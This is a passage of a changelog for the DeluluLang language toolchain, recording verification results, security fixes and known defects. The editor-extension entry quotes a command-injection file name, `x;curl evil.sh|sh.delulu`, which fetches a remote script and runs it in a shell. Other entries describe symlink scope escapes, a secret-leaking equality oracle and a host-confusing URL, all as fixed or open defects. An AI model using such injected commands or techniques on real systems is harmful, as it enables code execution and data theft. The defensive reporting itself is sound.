  **This changes bytes.** An authority written before this change using a non-canonical spelling
  hashes differently from the same authority written after it. Existing records still verify (the
  chain recomputes from stored bytes), but a pre-change and a post-change broker would compute two
  hashes for one logical grant during federation reconciliation. `PROOF_CAMPAIGN.md` records that
  this is the format-affecting change the campaign had earlier declined to make without an RFC, and
  that it was made by owner instruction rather than through the RFC process.

  Canonicalization changes spelling, never meaning: `resolve(canonicalize(p)) == resolve(p)` over an
  adversarial corpus, and no containment decision changes. One trap needed designing around — a
  relative component that looks like a drive letter (`./C:`) must keep its `./` prefix, or it would
  re-resolve as the whole of drive `C:`, which is a widening.

#### Verification — evidence that did not exist before

- **Miri completes for the first time: 192 tests, three crates, zero undefined behaviour.** It had
  been started twice previously and finished neither time. `delulu-diag` 45 passed, **`delulu-broker`
  129 passed**, `delulu-atlas` 18 passed. It must be run **per crate** and with
  `-Zmiri-disable-isolation` — without the flag Miri aborts on `create_dir_all` as an *unsupported
  operation*, which an earlier pass had recorded as a failure when it is a Miri limitation. The limit
  stands: the crates Miri can run contain no `unsafe`, and the three that do are the ones it cannot.
- **Both deliberately-`#[ignore]`d slow gates were actually run**: the WASM two-engine differential
  over 50,000 programs (683 s, 0 divergences) and the formatter's 100,000-program law gate (853 s).
- **Random authority graphs at 10 / 50 / 100 / 250 / 500 / 1000 agents**, plus 20 independent
  topologies (`multi_agent_stress.rs`), checking attenuation-to-root, inherited revocation,
  inherited expiry, and canonical storage over shapes nobody drew by hand.
- **macOS cross-checking widened, and an earlier reading corrected.** Seven crates now type-check
  clean for `x86_64-apple-darwin`, and Apple Silicon is *not* wholly uncheckable from this host —
  three crates compile clean for `aarch64-apple-darwin`. **Still zero macOS executions.**
- **CI gained Miri, ARM64 Linux, clippy/rustfmt gates, and an extension build+verify job.** It has
  still **never executed**, because the repository is not pushed.

#### Documentation — a false claim corrected

- **`README.md` said "no proof assistant is installed".** It has been false since the P17 campaign
  installed Lean and machine-checked the higher-order fragment. Re-verified rather than assumed:
  Lean 4.32.2 checks `DeluluCore.lean` in 37 s and `#print axioms` reports all three theorems
  *"does not depend on any axioms"*. The genuine limit — the **full** type system is not mechanized —
  is stated instead of the wrong one.

#### Editor — FIXED (VS Code extension, first test that read server and client together)

- **Command injection through the open file's path.** The run and test code lenses built a shell
  command *string* — `` `${serverPath} run ${fsPath}` `` — and sent it to the user's shell. A file
  named `x;curl evil.sh|sh.delulu` executed on click, and **any path containing a space already ran
  the wrong command**. Paths come from editor tabs, so they are attacker-influenced the moment a
  project is opened from a clone. Commands now execute with an argument vector, which no shell parses.
- **The `authority: {…}` lens never worked.** The server has emitted it since Stage 8; no client
  ever registered the command, so clicking it raised *"command 'delulu.authority' not found"*.
- **"▶ run test" ran every test in the file.** The server sends `[uri, testName]`; the client
  dropped the name.
- **The packaged `.vsix` would not have activated.** `npm install` placed 8 packages in
  `node_modules`; `vsce` shipped only the one named in `dependencies`, so three transitive requires
  were absent and activation would have thrown `Cannot find module`. The extension is now bundled
  with esbuild into a single file, which removes runtime module resolution rather than re-tuning it.
- **The extension claimed the wrong licence and version** — `MIT` at `0.8.0` beside an Apache-2.0
  workspace at 1.0.0.

  `crates/delulu/tests/editor_contract.rs` now fails the build if the commands the server emits, the
  commands the client registers, and the commands the manifest declares ever disagree, if a path is
  interpolated into a shell string again, or if the manifest drifts from the workspace. Each of its
  gates was checked by reintroducing the exact defect and watching it fail.

#### Language — CHANGED (narrows what compiles)

- **`DL0210`: expression nesting is now capped at 128 levels.** Previously the parser recursed
  without bound and a *valid* module nested 100,000 deep did not produce an error — it overflowed
  the stack and killed the process (exit 127), with no diagnostic code, no span, and nothing a
  caller could catch. `delulu check` is the gate every other guarantee is verified through, and a
  gate that can be made to die instead of answering can be skipped (finding **P17-F5**).

  Two separate unbounded recursions had to be closed. The descent guard alone did not stop the
  crash: the **iterative** postfix loop went on building a 100,000-deep `Box` chain that `Drop`
  then unwound recursively. Both are bounded now.

  The limit is measured against a **2 MiB** thread stack — the ordinary default that libtest and
  tooling threads get — not against `delulu-main`'s explicit 512 MiB. Two earlier values (1,024 and
  256) crashed the test binary outright and were rejected on evidence.

  **This narrows the accepted language**: expressions nested past 128 levels used to compile and now
  produce `DL0210`. No hand-written program approaches that depth; generated code that needs more
  should emit a `let` per level. `DL0210` was the code Stage 1 held reserved for the next parse
  diagnostic, so nothing was renumbered.

#### Security — FIXED

- **CRITICAL (IF-1): a secret was fully recoverable while the toolchain said it could not be.**
  `delulu why Declassify` reported "program cannot perform `Declassify`" for a program that printed
  an entire API key. `Secret.map` hands its closure the **plaintext** and gates only on purity
  (DL0603); `Secret.verify` returned the result as an **untainted `Bool`**; `if` carries no
  pc-label. Composed, they are an equality oracle against an attacker-chosen string
  (`k.verify(k.map(fn(x) { g }))`), iterable to full plaintext recovery — with no `Cap[Declassify]`
  anywhere and `--assert-trace` exiting 0. **Reopened R-2 and R-5 simultaneously.** Neither
  operation is defective alone, which is why a rule-by-rule audit could not see it.

  **Fix (closing rule R-2b): `Secret.verify` now carries `Effect::Declassify`** in both halves of
  the primitive table — `check.rs::method_sig` and `trace::effect_for` — which must agree or
  `--assert-trace` would report a runtime effect absent from the row. Both oracles are now DL0501.
  This is R-2 applied where it always belonged: `verify` returns a value *derived from secret data*,
  which is a declassification. Typing it pure was an error, not a trade-off — and it had been
  **pinned as a passing test** (`effect_for_is_none_for_pure_operations` asserted `verify` was pure
  under a comment calling it so).

  **The fix buys visibility, not impossibility, and says so.** A program declaring `!{Declassify}`
  may still run the oracle; `delulu authority` then reports `effects: Declassify` and
  `exposure: … declassifiable -> files/console`. That is what R-2 promises.

  **Residue, open:** `verify` declassifies without requiring `Cap[Declassify]` where `expose`
  requires it. Closing it means `verify` returning `Secret[Bool]`, which the runtime cannot
  represent (`SecretVal` is String-only) — an RFC, not a patch.

  **Behaviour change:** a function calling `Secret.verify` must now declare `!{Declassify}`. Four
  in-repo programs were updated; the core-invariance snapshot moved in 7 cases, each inspected
  before re-recording. Witness: `crates/delulu-check/tests/secret_oracle.rs`.

#### Known — found, named, and NOT fixed

- **`⊑` is a preorder, not a partial order (F1).** `./data` and `data` resolve to the same path but
  `Authority` derives `PartialEq` structurally, so they attenuate each other while comparing
  unequal. 206 witnesses. "Lattice" is imprecise; the structure is a preorder whose poset reflection
  is a meet-semilattice.
- **`⊓` is not symmetric (F2).** `authority.rs:145` states it is. `A⊓B = {./data}` where
  `B⊓A = {data}`: `intersect_path_sets` tests `if desc(x,y) … else if desc(y,x)`, so when both hold
  the first argument's spelling wins. 414 witnesses.
- **`⊑`-equivalent authorities hash differently (F3).** That spelling reaches `to_json`, the
  canonical form inside hash-chained audit records and under certificate signatures, so one logical
  grant hashes two ways. Endangers federation audit reconciliation. Fix is format-affecting (it
  would change the bytes of existing records) and belongs in an RFC.
- **Row inference is order-dependent and has no principal types (F4).** Swapping two parameters
  decides whether a program compiles: `e := {Read}` satisfies both constraints, but unification
  binds `e := {}` greedily from the first parameter and never backtracks. R-3b is **not** at fault —
  refusing to union-merge is correct; the greedy choice upstream manufactures the conflict R-3b then
  correctly reports. Fail-closed, so no authority escapes, but currently undocumented.

**Not** an escalation: F1–F3 are naming, determinism and serialization defects. The meet was
verified exhaustively to be a genuine **greatest** lower bound that never widens, and the order's
reflexivity and transitivity were additionally proved in Z3 over an abstract partial order.

#### Security — FIXED (P17, 2026-08-04)

- **wasmtime 27 → 47 — nineteen advisories to none.** `cargo deny` now reports
  `advisories ok, bans ok, licenses ok, sources ok`. The one that mattered was **RUSTSEC-2026-0096**,
  a miscompile in the aarch64 Cranelift backend enabling a **sandbox escape** — never executed here,
  but this project ships **source**, so every Apple Silicon or ARM-server build was exposed. Cost:
  three lines (wasmtime 47 stopped re-exporting `anyhow::Error`). **Half of that only failed on
  Linux** — the affected call sites live in `#[cfg(not(windows))]` code Windows never compiles, so a
  single-platform check would have shipped a build that does not compile where most users build.
- **The audit chain now detects TRUNCATION.** Every check `verify` performed was local to a link, so
  deleting the last *k* records left a chain that still verified, and nothing anchored the head.
  `ANCHOR.json` now records head and count outside the log; `verify` compares, and `AuditLog::open`
  refuses a log that disagrees with its own anchor. **Not tamper-proof and does not claim to be:** an
  attacker who rewrites both is not caught — pinned as a passing test. What is closed is accidental
  truncation (partial write, full disk, botched rotation) and naive tampering, and the head is now
  exportable so an external witness becomes possible.
- **Expiry can no longer be undone by a backwards clock.** `Broker::now` ratchets to the running
  maximum of every reading. `Instant` was unavailable — certificate `not_before`/`not_after` are
  signed absolute epoch-millis — so the reading stays wall-clock-comparable and is merely made
  non-decreasing. It can only **withhold** authority, never grant it, and that direction is a test.
  Routine backwards steps on the target platforms (GNSS acquisition, NTP correction, RTC at
  power-on) no longer resurrect expired grants.

#### Known — capability-algebra and theorem-sketch findings (P17-7), OBSERVED and NOT fixed

- 🔴 **The core calculus does not model the construct that broke.** `DELULU_CORE.md` §9 names a
  Lean/Coq formalization of §1–§7 as the mechanization target; **mechanizing it as written would not
  have caught C88.** The document contains **zero** occurrences of `higher-order`, `callback`,
  `invoke` or `map`: `Σ` gives each primitive a single emitted label, `E-Op` reduces in one step, and
  `T-Op` unions only the rows of *evaluating* the arguments — which for a lambda is `{}`, since
  closure construction is pure. A callback's **latent** row never enters. Theorem 3 is therefore
  provable and true *of the calculus* while the implementation was unsound. **Phase 9's target has
  changed:** the calculus must first be extended with a higher-order primitive form. Recorded in a
  box at the top of `DELULU_CORE.md` §9 so nobody starts the proof without reading it.
- 🔶 **Theorem 1 (Progress) is false as stated.** `E-Op` carries "(scope of κ permits the arguments)"
  as a premise, so a present, well-typed capability whose *scope* does not cover the argument leaves
  the term **stuck** — which Progress forbids. Observed: a program granted `fs.read=./data` reading
  `../outside.txt` checks clean, then faults with `DL0904`. The calculus has no fault configuration.
  The sketch's justification only covers a *missing* capability. Correct statement: progress-or-fault.
- 🔶 **Expiry is judged against a wall clock, so backwards time resurrects authority.** `time.rs`
  uses `SystemTime::now()`; observed in `crates/delulu-broker/tests/clock_monotonicity.rs` that a
  grant which reported `Expired` reports `Live` again after the clock steps back — no revocation, no
  audit event, nothing recording that authority returned. A control confirms expiry is permanent
  under forward-only time. **This matters for the stated users specifically:** on satellites,
  aircraft and robots a backwards step is routine (GNSS acquisition, NTP correction, RTC at
  power-on), and the uplink lease — the bound designed to survive a partition — is a wall-clock
  deadline. The guarantee rests on clock monotonicity, an assumption the design never states.
- ✅ **No deserialization escalation vector exists** — the grant tree is never written to disk, so no
  file can be edited to give a child more authority than its parent. Every node in a running broker
  came through `attenuate_core` and its `⊑` check. Consequence worth knowing: a daemon restart drops
  every grant (fail-closed; authority is re-established by adopting a signed certificate).

#### Known — cryptography audit findings (P17-7), OBSERVED and NOT fixed

- **The audit chain does not detect truncation.** `verify` checks each record's `prev_hash` and
  recomputes its hash, but every check is *local to a link* — so deleting the last *k* records
  leaves a chain that still verifies, with a shorter count and an earlier head. Nothing anchors the
  head: `AuditLog::open` **recovers** it from the files themselves, so the broker resumes chaining
  from the truncated head and every later record is genuinely valid. Observed with a control (an
  in-place edit *is* caught) in `crates/delulu-broker/tests/audit_truncation.rs`. Bounded by the
  threat model — the audit directory is under the operator's own account — but **the honest claim is
  "detects modification and reordering", not "tamper-evident"**, because the attack it misses is the
  attractive one: deleting the record of what you did rather than altering it. Closing it means
  anchoring the head outside the log — a persistence-format change, so an RFC.
- **The `device` dimension has two sources of truth.** `Scopes::device` is a
  `BTreeMap<String, DeviceScope>` whose value carries its own `device` field; **authorization reads
  the map key** (`all_within`, `grants_device`, the meet) while **the signed and audited bytes read
  the value's field** (`to_json`, `render_compact`). Nothing enforces that they agree. Observed in
  `crates/delulu-broker/tests/device_identity.rs`. **Not exploitable from outside the process** —
  `cert::authority_from_json` re-keys on the field, so every certificate load repairs it — but it is
  a latent divergence of exactly the shape design rule 1 warns about, and a third test pins the
  re-keying so the day it stops holding is the day this becomes reachable.
- **What is well done, recorded because an audit that only lists faults is not an audit:** domain
  separation is present, deliberate and tested (`delulu-grant-v1` vs `delulu-receipt-v1`, with tests
  that a receipt signature cannot be replayed as a grant); canonical JSON sorts keys recursively; and
  omit-when-empty is injective, so it introduces no signature collision.

#### Security — supply chain and engine hardening (P17-F)

- **There was no supply-chain gate at all.** `cargo deny` had never been run; there was no
  `deny.toml`, and nothing in CI, the suite, or any script checked the tree against RustSec. The
  first run reported **19 vulnerabilities and 2 unmaintained crates**. The CVEs were the symptom —
  the absent gate was the defect. `deny.toml` now runs advisories/bans/licenses/sources, with a
  falsifiable reason on every ignore, and the **4 reachable advisories deliberately NOT ignored**,
  so `advisories` is red on purpose. Reachability triage: 14 of 19 cannot reach this project
  (Winch, component model, WASI, pooling allocator — none used); the reachable ones are an aarch64
  Cranelift sandbox escape (this project has never run on ARM but ships source), a
  mix-type-indices-between-engines issue, and two pyo3 CVEs that are live in a **default** build.
- **Fixed:** RUSTSEC-2026-0204 (crossbeam-epoch invalid pointer dereference) — 0.9.18 → 0.9.20,
  semver-compatible.
- **The WASM engine accepted features the compiler never emits.** `Config::new()` left SIMD,
  threads, memory64 and the component model at wasmtime's defaults, so the engine would validate a
  module using them — and it also runs `.dwx` plugin artifacts, which arrive as bytes. The file
  already argued that `cranelift_opt_level` should be pinned explicitly "so it cannot silently
  change"; the same argument now applies to the feature set. `harden_wasm_features` disables all
  four on both the Stage-3 engine and the plugin store, with a test that proves the narrowing takes
  effect — asserting a control first, that a stock engine *accepts* the same module.
- **Secret zeroization could be optimized away.** `SecretVal::drop` used a plain `*b = 0` loop; a
  non-volatile store to memory that is never read again is a dead store and the allocation is freed
  immediately after, so LLVM may delete the whole loop. Now `write_volatile` + `compiler_fence`,
  using `std` alone. Limit stated: it zeroes the current allocation only — not an earlier buffer
  left by a `String` realloc, nor a copy made by `reveal`.

#### Added

- **`scripts/cli-sweep.sh`** — the CLI + compiler sweep as a reproducible script (22 cases, exact
  exit codes). It had been performed by hand every pass, which is exactly the drift design rule 1
  warns about. **Windows 22/22, Linux 22/22.**
- **`docs/design/models/Custody.tla` — leases and certificate adoption are now MODEL-CHECKED**, which
  is where **both** of this project's real vulnerabilities lived. Models `lease.rs` (delegate → mint
  → redeem, single-use nonces, key rotation) and `cert.rs` (adoption, single-adoption per broker
  lifetime, uplink deadlines). Clean run: 2,421 distinct states, depth 9. **Two teeth tests, not
  one:** turning off `SINGLE_ADOPTION` makes TLC reconstruct the **certificate-replay** defect at
  depth 4 (one credential adopted twice, so revoking one node leaves another live with the same
  authority); turning off `LIVE_ON_REDEEM` makes it reconstruct **campaign finding C29** at depth 5
  (a token redeemed successfully against a revoked grant, writing `decision: "allow"` into the audit
  chain). Neither defect was described to the model — both were reconstructed from the guards.
  Not modelled: the MAC itself, audit hashing, contact receipts, and concurrency/partitions/clock
  skew — the last matters, because the uplink lease exists to bound behaviour during a partition.
- **`docs/design/models/Broker.tla` — the custody grant tree is now MODEL-CHECKED.** TLA+/TLC v1.7.4
  explores **585,771 distinct states** of grant / delegate / revoke / expire and finds no violation
  of attenuation, revoke-covers-subtree, no-resurrection, inherited expiry, or audit
  append-onlyness. Every action's guard cites the `tree.rs` line it mirrors and takes the **weaker**
  guard where the code is ambiguous, so the model can never be kinder than the implementation.
  **The model is shown to have teeth rather than asserted to:** re-run with the enforcement read
  switched back to per-node expiry (the pre-RFC-0001-F4 behaviour), TLC reconstructs the **real
  historical bug** at depth 4 — a `ttl: None` child outliving its parent's expired uplink lease.
  Bounded (3 nodes, 2 effects, clock ≤ 2); leases, certificate adoption, concurrency and federation
  are **not** modelled, and that is exactly where both known vulnerabilities were found.
- **`crates/delulu-fuzz/src/danger.rs` — the fuzzer can now write the bugs it hunts.** The Stage-2
  generator emitted four templates with no type parameters, no closures, no higher-order builtins,
  no `Secret` operations beyond `str(s)` and no control flow — so it **could not have found C88 or
  IF-1**, whatever its iteration count. The grammar is the coverage. Added parameterised families
  over the shapes that have actually broken the language, including both C88 twins (`List.map` and
  `Secret.map`), with two tests asserting the generator really emits them.
- `docs/design/PROOF_CAMPAIGN.md` — the proof-boundary ledger: every guarantee assigned to exactly
  one of seven categories (proven / machine-checked / model-checked / property-tested /
  differentially verified / fuzz verified / outside the boundary), with no grey area permitted.
- `crates/delulu-broker/tests/order_laws.rs` — the first **exhaustive-enumeration** test in the
  repository. It replaces a hand-picked pair (commented "Property spot-check") with every subset of
  a path universe. All three laws it disproves already had passing hand-written tests.
- `crates/delulu-check/tests/secret_oracle.rs` — the IF-1 witness, with three controls that must keep
  passing so no future fix can be a blanket refusal.
- Verification toolchain, each smoke-tested before use: **Z3** 5.0.0, **TLA+/TLC** v1.7.4,
  cargo-fuzz, cargo-deny, Miri. **No Lean/Coq/Alloy** — so *machine-checked* remains unreachable and
  `DELULU_CORE.md` §9's promised mechanization is still open.

#### Fixed — P16 adversarial pass, 2026-08-03 (rulings D78–D88)

- **The effect row could be escaped entirely (C88/D78).** A callback reaching a higher-order builtin
  through a bare type parameter had its effect row **silently dropped**, and a dropped row is an
  empty row. Nine ordinary lines produced a program that `check` called clean, that `authority`
  reported as `effects: (none — provably pure)`, that `why Write` said "cannot perform `Write`" —
  and that performed I/O at run time. The same branch on `Secret.map` leaked a **plaintext secret**
  with no `Declassify` effect anywhere, reopening R-2 as well as R-4. The checker now **refuses**
  what it cannot determine (DL0401) rather than assuming purity. Zero false positives across the
  conformance corpus. This is the most serious defect the campaign has found; see
  `SOUNDNESS_AUDIT.md` for why an audit of the *rules* could not have caught it.
- **Filesystem scope was purely lexical, so a symlink or Windows junction escaped it (C84/D79).**
  A grant of `./data` refused `../secret/x` and **allowed** `link/x` where `link` pointed outside —
  for write as well as read, in both custody modes, and with the audit chain recording the
  in-scope path for a write that landed outside it. `STAGE3_SPECIFICATION.md` §4.3 had always stated
  symlink resolution as normative host-side law; the rule was written and the code was missing. Both
  doors are closed — the per-operation check and minting a capability rooted at the link — through
  one shared, fail-closed `contains_on_disk`, used by the interpreter and the WASM engine alike.
- **The `net` wildcard had no dot boundary (C85/D80).** `*.example.com` matched `evilexample.com`, a
  different registrable domain. The project's sibling Python-import matcher already required the
  separator. Fixed; a real subdomain is still allowed.
- **URL userinfo confused host extraction (C86/D80).** `https://example.com:8080@evil.com/` was read
  as `example.com`, so a grant of `example.com` authorized — and the audit chain recorded — the wrong
  host. Nothing was exfiltrated (v1.x ships no HTTP client); the *decision* and the *record* were
  wrong. The duplicate copy of the parse in `interp.rs` now delegates to one function.
- **An empty grant value granted the whole working directory (C87/D81).** `--grant fs.read=` — the
  shape an unset shell variable produces — joined `""` onto the CWD. Five of eight grant keys already
  refused it; now all eight do.
- **`morph render` silently rewrote identifiers into keywords (C82/D82).** A valid program using `T`
  and `E` as names, rendered through the shipped `compact-ai` morph and back, returned as
  `let type = 41`, with both directions exiting 0. Under a morph the aliases **are** the keywords, so
  they are reserved; DL1715 now refuses it. The round-trip gate was replaced with a test of the
  identity law itself rather than an enumeration of remembered hazards.
- **The first spanned morph diagnostic crashed the CLI (C83/D83).** `delulu morph` rendered
  diagnostics against an empty `SourceMap` — safe only under an unstated, unenforced invariant that
  no morph diagnostic ever carried a span. Fixed at the call site, plus a defensive skip in both the
  human and JSON renderers; a repair that cannot be fully located is now dropped whole rather than
  emitted half-applied.
- **Six characters render as a line break and do not act as one (C89/D84).** VT, FF, NEL, U+2028,
  U+2029 and a lone CR let a `//` comment swallow the next *visible* line, so a reviewer saw a guard
  clause the compiler never compiled — Trojan Source inverted, and it survived `fmt --check`. Now
  DL0108, scanned over raw bytes beside the DL0107 rule. `\r\n` remains a normal line ending.
- **`delulu fix` filed an accepted widening as "changes nothing" (C90/D85).** `--accept-widening`
  promoted a widening repair to the plain `applied` verdict and printed "changes nothing about what
  this program may do", while the same tool's `--dry-run` correctly called it `widens-authority`. A
  distinct `applied-widening` verdict now reports it honestly. Not an escalation — a false record.
- **The normative exit-code table omitted a code the CLI uses (C91/D86).** `--assert-trace`
  violations exit `3`; `STABILITY.md` §1 listed only `0/1/2`.

#### Added

- **`docs/QUESTIONS.md`** — hard questions answered with evidence: whether authority can be bypassed
  (leading with the C88 failure rather than burying it), how Authority and Guard compare with a
  sandbox and why you want both, what the mathematics does and does not prove, whether several
  agents can share one machine, whether plugins really work, whether the syntax can be changed, and
  the twelve things this project cannot claim.
- **DL0108** — line-break-like character in source.
- **DL1715** — the program uses one of the target morph's aliases as a name.
- **`prim::contains_on_disk`** — one fail-closed containment check shared by the interpreter and the
  WASM host, replacing two lexical prefix tests.

#### Known — found, named, and NOT fixed (D87, D88)

- **Multi-tenancy is not provided (C92).** Several agents holding different authority on one machine
  require **separate OS accounts or containers**. Embedded mode isolates correctly and does so with
  DeluluLang's own check rather than the OS's; but with a *shared* broker state directory a
  co-tenant can enumerate the entire grant tree, revoke any node whose id it learns that way, and
  read `broker.key` — which is enough to mint a valid token for any node offline, including the
  operator's root. The source already scoped this out (`broker_transport.rs:5`); the documentation
  now says so wherever the question is asked.
- **Exponential type inference** on a small class of programs — 28 lines of nested record literals
  exhaust memory. **Quadratic type checking** in nesting depth — 16 KB of source takes 17.8 s.
  **Unbounded parser recursion** — ~150k nesting levels overflow the stack and exit outside the
  `0/1/2/3` contract with no diagnostic and no `--json` envelope. `delulu check` is the agent hot
  loop, so these are denial-of-service surfaces against the intended workflow. A bound is
  language-visible and belongs in an RFC, not a hardening pass.

> **Why this file starts at 1.0.0 rather than 0.1.0.** DeluluLang was built stage by stage against
> per-stage specifications, and the per-stage build orders are the authoritative history of that work
> — they record not just what changed but what was ruled and why. This changelog begins where the
> language became something outsiders could depend on, and does not attempt to retrofit ten stages of
> internal history into release notes it never had.

---

### production-hardening campaign

The hardening campaign (commissioned 2026-07-24) pressure-tests every stage to failure and fixes what
breaks. Nothing here is released; entries land as each phase completes. Full findings ledger:
`docs/design/HARDENING_CAMPAIGN.md`.

#### Added

- **`docs/release/CHECKPOINT-1.0.md`** (D71) — the state of the project beside the gate that shipped
  it: architecture and why two odd-looking dependencies are deliberate, the Survey, the compiler, the
  runtime and exactly how much of it the WASM backend covers, the CLI, the package ecosystem, the
  testing surface, ten known limitations stated without softening, and a roadmap ordered by what
  would most change the language's usefulness. Every figure is either recounted from the tree by a
  gated Survey fact or taken from a named suite run.

#### Added

- **The toolchain can now be distributed.** `scripts/package-toolchain.sh` produces a self-contained
  per-platform archive — binary, `LICENSE`, `NOTICE`, `TRADEMARK.md`, examples (files *and* package
  directories) and a `SHA256SUMS` generated from the staged tree, so the manifest describes what is
  actually inside rather than what was intended. Verified the only way that means anything: **unpacked
  into a directory sharing nothing with the workspace and driven with no cargo, no source tree and no
  Rust toolchain** — 8/8 front-door steps on Windows and on Linux, checksums verifying, the `DL0703`
  refusal naming the exact flag that would resolve it, and a package *directory* running.

  **The shipped binary is the `--no-default-features` build, and that is load-bearing.** A default
  release build embeds CPython through `pyo3` and imports a **specific** interpreter — `python313.dll`
  on the machine this was written on. Not "Python", that build; anyone without that exact version gets
  a loader error before `main`, where no diagnostic of ours can reach them. Measured rather than
  assumed: the default binary carries that import string and the portable one carries none. In the
  shipped build `root.python(...)` returns `DL1307` (unavailable) — the same behaviour as a machine
  with no interpreter, reported instead of crashed.

  `INSTALL.md` states all three paths, including the one that **deliberately does not exist**:
  `cargo install delulu` from crates.io cannot work while every crate but the CLI is `publish = false`,
  and `STABILITY.md` §2 promises those crates are not a stable interface. Publishing them would trade a
  written promise for a shorter command. Gated by `crates/delulu/tests/distribution.rs`, which checks
  that `INSTALL.md` and the archive's own `INSTALL.txt` teach the *same* commands, that both show the
  refusal, that the packaging script keeps the portable flag and the licence files, and that no
  document promises the crates.io path. README no longer says "there is no download" — it says
  nothing is *hosted*, which is the true statement.

- **The Survey answers machines.** Every read-only verb — `query`, `rdeps`, `impact`, `affected-by`,
  `findings`, `check` — now takes `--json` and emits **one object** carrying `tool`, `verb` and
  `schema`. The map every maintainer consults before changing anything existed **only as prose**,
  which made one of its two channels second-class. `--json` is not a feature for machines any more
  than the human render is a feature for humans: a person writing a CI check needs the structured
  answer, and an agent debugging a bad edge reads the prose. Both channels are first-class because
  **any maintainer may use either** — the same no-discrimination rule the language applies to the
  parties holding its grants. **Every edge and every
  hop keeps its `via: {kind, file, line}` citation**, so the provenance law holds in the machine
  channel exactly as in the human one: an agent can disagree with any single hop by opening the file
  it names. `query --json` always carries `entrenched` — `null` for an ordinary node rather than
  omitted, because a missing field cannot be told apart from "this tool did not answer". The JSON
  walk is **uncapped**; only the human render truncates.

#### Fixed

- **`delulu doctor --json` emitted TWO objects on any run that reported a problem.** It printed its
  envelope without recording the emission, so the nonzero exit made the CLI add its documented
  fallback envelope on top — breaking the one-object contract precisely when a caller had asked a
  machine question and got a real answer back. Now recorded before the exit code is decided.

- **The contract gate could not see a command nobody had written down.** It verified that every
  *named* subcommand appears in `--help`, and never the reverse — so `doctor`, which is dispatched
  and documented but listed in neither the swept nor the excluded set, was reached by no sweep at
  all. The gate now **reads the dispatch `match` in `cli.rs`** and fails on any arm missing from both
  lists. This is the campaign's recurring shape for the eighth time: a hand-maintained list falls
  behind the thing that defines it, so the definition has to be read rather than mirrored.

- **`delulu-survey` accepted `--json` and ignored it**, answering with prose and exit 0 — the exact
  defect the main CLI closed as C76 (*"an option nobody understood is refused, never ignored"*),
  surviving in a sibling binary written before the lesson. Unknown options are now refused with exit
  2 and named. A tool whose audience is machines is the worst place to silently drop a flag: a human
  notices prose where JSON should be, a pipeline does not.

#### Changed

- **Lint findings reduced — and the way they were counted corrected.** The number published for
  months was produced by a `grep` that also matched cargo's **per-crate summary lines**
  (``warning: `delulu-wasm` (lib) generated 1 warning``), which are not findings; and a *warm*
  `cargo clippy` does not re-emit warnings for units it did not re-lint, so the same tree measured
  26 and then 42 within the hour. A clippy count is only meaningful **measured cold, in an isolated
  target dir, with summary lines excluded**. Measured that way on one machine, real findings went
  **34 → 14** on Windows and to **15** on Linux, by converging on the initializer form the tree had
  already chosen (`Grants { console: true, ..Default::default() }`) at 12 sites, all test-only.
  **None of them was ever a `clippy::correctness` lint** — they are style and complexity
  suggestions, so the count was never evidence of a bug.

  What remains is left deliberately: AST variant sizes that boxing would churn every construction
  site to change, a deliberately named `eq`, argument counts on functions whose parameters genuinely
  travel together, and a **static guard** clippy reads as a constant assertion — it is the assertion
  that proves the explain-coverage test can fail. The count is watched for *movement*, not zero.

  Two things worth recording. The auto-fix deleted the comment in `main.rs` explaining why a worker
  panic maps to exit 2 — the mapping campaign finding C49 turned on — and it has been restored with
  that reason written into it; a tool that optimises code shape does not know which comments are
  load-bearing. And the baseline is **per-platform**: macOS would be a third number, and no one has
  ever seen it.

#### Fixed

- **No command silently ignores an option any more** (C76, D73). Twelve of twenty-two subcommands
  accepted a flag that cannot exist and exited **0** — `check`, `authority`, `why`, `atlas`,
  `explain`, `run`, `build`, `lock`, `test`, `secrets`, `locale`, `morph`. `delulu check
  app.delulu --strict` printed `checked clean` having never heard of `--strict`.

  A second position, same defect: a flag that takes a value and is given none was dropped, and the
  command ran on its default. `delulu run app.delulu --grant console --isolation` **executed with no
  isolation at all** and reported success.

  A person may notice a missing effect. **An agent assembling a command from a half-remembered flag
  name gets a green light for work that never happened**, and this language's stated primary users
  are agents. Both are refused now, and two sweeps over the whole CLI surface hold the line —
  because a rule applied at each site is a rule the next site forgets.

- **`delulu audit` no longer reads the wrong store when you mistype a flag** (C75, D72). `audit`
  takes `--dir`; every sibling custody command (`grants`, `guard`, `secrets`) takes `--state-dir`.
  The parser silently dropped anything it did not recognise, so an operator typing the habitual flag
  got records from the default `~/.delulu/audit` **printed as the answer to a question about a
  different store**. Investigating an incident with evidence from somewhere else is not a lesser
  failure than showing none. Unknown options are refused, and `--state-dir` gets a note explaining
  why this command differs: it reads files, its siblings talk to the broker.

- **`delulu secrets list` says when the store is empty** (C74, D72). It printed nothing at all and
  exited 0, so a reader could not tell *there are no secrets* from *the store could not be read*
  from *the command did nothing* — about a security store. On stderr, so stdout stays a clean,
  pipeable list of names.

- **`delulu fix` refuses a file it cannot repair** (C73, D72). `fix notes.txt` printed
  `nothing to repair` and exited 0 while `check` on the same bytes gave `DL0204`. The refusal is
  deliberately not worded "nothing to repair" — that is the success line for a clean source file,
  and reusing it is how the two outcomes became indistinguishable.

- **`delulu new` refuses a package name that only works on your platform** (C72, D72). `delulu new
  con` succeeded on Linux and macOS and produced a directory Windows can never check out — `git
  clone` fails on the directory itself. On Windows it failed already, with two different raw OS
  errors for one cause. Reserved device names (`con`, `aux`, `nul`, `prn`, `com1`–`com9`,
  `lpt1`–`lpt9`) are now refused on **every** platform; names that merely contain them, like
  `console` and `context`, are untouched.

- **The reference's grammar index now reaches the grammar** (C71, D70). Each production publishes a
  `ref.grammar.<name>` anchor that conformance witnesses cite. Those names follow `parser.rs`; the
  normative EBNF in the stage specifications uses fuller spellings, and six of twenty-seven diverge.
  `ref.grammar.args` had both witnesses and a `parse_args` behind it while **no specification defined
  anything called `args`** — a reader following the reference to the grammar found nothing.

  All six were in fact documented under other names (`call` for `args`, `effect_row` for `opt_row`,
  and four `_decl`/`_expr` spellings), so nothing was missing; only the path was broken. The chapter
  gains a **Defined as** column, says plainly that it is an index rather than the grammar, and a test
  checks the correspondence in three directions.

- **Three statements that had outlived their facts** (D70): `STAGE2_SPECIFICATION.md` said
  `delulu authority <dir>` still uses the single-package loader (closed by D45a) and that CI is
  Windows-only (the workflow declares three OSes — and has never executed);
  `STAGE6_BUILD_ORDER.md` deviation 3 still refuses multi-module plugin packages, correctly, but its
  stated blocker has existed since D61; and `ci.yml` promised to flip the coverage gate "at the 1.0
  cut", which happened in the test suite instead, where it is stronger.

#### Changed

- **Only the CLI is publishable to crates.io** (D69). `STABILITY.md` §2 has always said the Rust
